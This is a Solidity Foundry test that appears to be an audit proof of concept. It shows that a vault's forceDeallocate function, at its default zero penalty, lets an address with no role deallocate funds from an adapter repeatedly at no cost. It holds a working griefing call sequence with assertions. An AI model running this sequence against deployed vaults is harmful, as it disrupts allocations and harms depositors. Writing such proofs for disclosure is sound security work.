// SPDX-License-Identifier: GPL-2.0-or-later
pragma solidity ^0.8.0;

import "./BaseTest.sol";
import {AdapterMock} from "./mocks/AdapterMock.sol";

/// @title Finding2_PoC
/// @notice PoC: forceDeallocate bypasses allocator/sentinel access control
/// @dev When forceDeallocatePenalty == 0 (default), anyone can call forceDeallocate at zero cost.
///      With penalty > 0, the internal withdraw() requires allowance[onBehalf][msg.sender],
///      which provides partial mitigation but does NOT fix the missing authorization check.
contract Finding2_PoC is BaseTest {
    AdapterMock adapter;
    address attacker;
    address victim;

    function setUp() public override {
        super.setUp();

        attacker = makeAddr("attacker");
        victim = makeAddr("victim");

        adapter = new AdapterMock(address(vault));

        vm.prank(curator);
        vault.submit(abi.encodeCall(IVaultV2.addAdapter, (address(adapter))));
        vault.addAdapter(address(adapter));

        increaseAbsoluteCap("id-0", type(uint128).max);
        increaseAbsoluteCap("id-1", type(uint128).max);
        increaseRelativeCap("id-0", WAD);
        increaseRelativeCap("id-1", WAD);

        // Fund victim and deposit
        deal(address(underlyingToken), victim, 10_000e18);
        vm.startPrank(victim);
        underlyingToken.approve(address(vault), type(uint256).max);
        vault.deposit(1000e18, victim);
        vm.stopPrank();

        // Allocator allocates to adapter
        vm.prank(allocator);
        vault.allocate(address(adapter), hex"", 1000e18);
    }

    /// @notice Core bug: anyone can call forceDeallocate when penalty == 0 (default).
    /// Bypasses the isAllocator/isSentinel check that deallocate() enforces.
    function test_anyone_can_forceDeallocate_zero_penalty() public {
        // Verify: penalty is 0 by default
        assertEq(vault.forceDeallocatePenalty(address(adapter)), 0, "penalty should be 0");

        // Verify: attacker has no role
        assertFalse(vault.isAllocator(attacker), "attacker is not allocator");
        assertFalse(vault.isSentinel(attacker), "attacker is not sentinel");

        // Verify: deallocate() correctly blocks non-allocator
        vm.prank(attacker);
        vm.expectRevert(ErrorsLib.Unauthorized.selector);
        vault.deallocate(address(adapter), hex"", 100e18);

        // BUG: forceDeallocate() has NO authorization check
        // With penalty=0, penaltyAssets=0, penaltyShares=0 → no-op withdraw → no allowance needed
        vm.prank(attacker);
        uint256 penaltyShares = vault.forceDeallocate(address(adapter), hex"", 100e18, victim);

        // Zero penalty = zero shares burned = zero cost griefing
        assertEq(penaltyShares, 0, "penalty shares should be 0");

        // Adapter lost 100e18, vault gained 100e18
        assertEq(underlyingToken.balanceOf(address(adapter)), 900e18, "adapter balance");
        assertEq(underlyingToken.balanceOf(address(vault)), 100e18, "vault balance");

        // Attacker can repeat at zero cost, disrupting all allocations
        vm.prank(attacker);
        vault.forceDeallocate(address(adapter), hex"", 100e18, victim);
        vm.prank(attacker);
        vault.forceDeallocate(address(adapter), hex"", 100e18, victim);

        // All 300e18 deallocated with zero penalty
        assertEq(underlyingToken.balanceOf(address(adapter)), 700e18, "adapter after 3 calls");
    }

    /// @notice Contrast: deallocate() correctly requires authorization
    function test_deallocate_requires_authorization() public {
        vm.prank(attacker);
        vm.expectRevert(ErrorsLib.Unauthorized.selector);
        vault.deallocate(address(adapter), hex"", 100e18);

        // Only allocator can deallocate
        vm.prank(allocator);
        vault.deallocate(address(adapter), hex"", 100e18);
    }
}
